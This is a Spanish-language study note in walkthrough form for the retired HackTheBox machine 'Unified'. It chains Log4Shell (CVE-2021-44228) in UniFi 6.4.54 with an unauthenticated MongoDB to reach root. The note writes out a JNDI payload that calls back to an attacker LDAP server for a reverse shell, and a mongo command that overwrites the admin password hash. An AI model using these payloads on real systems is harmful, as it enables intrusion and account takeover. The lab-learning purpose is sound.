---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Unified"
formato: máquina
leido: 
aliases:
  - HTB Unified
  - Unified
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-unified

## De qué va

Máquina **Unified** de HackTheBox (Linux, Fácil, retirada). Cadena **web → root** sobre **Log4Shell**: UniFi 6.4.54 es vulnerable a **CVE-2021-44228**, la base **MongoDB** sin auth deja reescribir el hash del admin, y el panel guarda la pass SSH de root en claro.

## Cadena en una línea

`nmap` → **UniFi Network 6.4.54** (8443) → **CVE-2021-44228 (Log4Shell)**: payload JNDI en el campo `remember` del login → **rogue-jndi** sirve el comando → reverse shell → **MongoDB** (27117, base `ace`, sin auth) → reescribo el `x_shadow` del `Administrator` con un hash propio (`mkpasswd`) → login al panel → *Settings → SSH Authentication* tiene la pass de root en claro → `ssh root`.

## Foothold — Log4Shell (CVE-2021-44228)

> **Técnica:** [[MOC - Deserialización]] · [[CVE-2021-44228 - Log4Shell]] · [[JNDI injection - rogue-jndi]]
>
> 1. UniFi **6.4.54** en 8443. El login loguea el header/campo `remember` con Log4J → **JNDI injection**.
> 2. Payload en el POST (JSON, entre comillas por las llaves):
>    ```json
>    "remember": "${jndi:ldap://<tun0>:1389/o=tomcat}"
>    ```
>    `rogue-jndi` sirve una clase que ejecuta mi comando (reverse shell base64). Verifico el callback con `tcpdump -i tun0 port 389`.
> 3. **Confirma:** shell interactiva (usuario `unifi`).

^foothold

## Root — MongoDB sin auth → pass SSH en claro

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] · [[MongoDB sin autenticación - manipulación de datos]] · [[Búsqueda de credenciales en Linux - matriz de referencia]]
>
> 1. `ps aux | grep mongo` → **MongoDB en 27117**, base `ace` (UniFi), **sin auth**.
> 2. Reescribo la pass del admin del panel con un hash propio:
>    ```bash
>    mkpasswd -m sha-512 Password1234   # genera $6$...
>    mongo --port 27117 ace --eval 'db.admin.update({"_id":ObjectId("...")},{$set:{"x_shadow":"$6$..."}})'
>    ```
> 3. Login al panel como `administrator:Password1234`. *Settings → Site → SSH Authentication* muestra la pass de root **en claro**: `NotACrackablePassword4U2022`.
> 4. **Confirma:** `ssh root@...`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[CVE-2021-44228 - Log4Shell]] · [[JNDI injection - rogue-jndi]] · [[MongoDB sin autenticación - manipulación de datos]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-unified`)
- [ ] Candidato a zettel: **Log4Shell** — `${jndi:ldap://...}` en cualquier campo logueado; `rogue-jndi` como servidor. Enlace naranja arriba.
- [ ] Candidato a zettel: **MongoDB sin auth** — reescribir el `x_shadow`/hash de un usuario del panel para tomar su cuenta. Enlace naranja arriba.

## Notas

Box didáctico de **Log4Shell**: el payload entra por un campo que la app loguea (`remember`), el JNDI apunta a tu LDAP, y `rogue-jndi` devuelve la clase que ejecuta. El root encadena dos descuidos: **MongoDB sin autenticación** (reescribís el hash del admin a voluntad) y el panel de UniFi que **almacena la pass SSH de root en texto plano**.
